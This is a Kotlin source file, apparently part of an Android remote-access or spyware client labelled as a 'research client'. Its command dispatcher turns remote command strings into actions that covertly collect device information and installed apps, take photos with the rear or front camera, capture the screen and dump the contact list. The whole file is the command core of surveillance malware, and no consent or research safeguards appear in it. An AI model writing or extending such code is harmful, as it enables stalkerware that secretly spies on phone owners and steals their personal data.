package com.security.AndroidResearchClient.client.command

import android.content.Context
import com.security.AndroidResearchClient.client.camera.CameraCapture
import com.security.AndroidResearchClient.client.collectors.AppListCollector
import com.security.AndroidResearchClient.client.collectors.ContactsCollector
import com.security.AndroidResearchClient.client.device.DeviceInfoCollector
import com.security.AndroidResearchClient.client.screen.ScreenCaptureHelper

object CommandExecutor {

    fun execute(command: String, context: Context): String {
        return when (command) {
            "device_info" -> DeviceInfoCollector.collect().toString()
            "list_apps" -> AppListCollector.collect(context)
            "take_photo" -> CameraCapture.capture(context)
            "take_photo_front" -> CameraCapture.capture(context, useFrontCamera = true)
            "screenshot" -> ScreenCaptureHelper.capture(context)
            "dump_contacts" -> ContactsCollector.collect(context)
            "ping" -> "pong"
            else -> "unknown_command: $command"
        }
    }
}
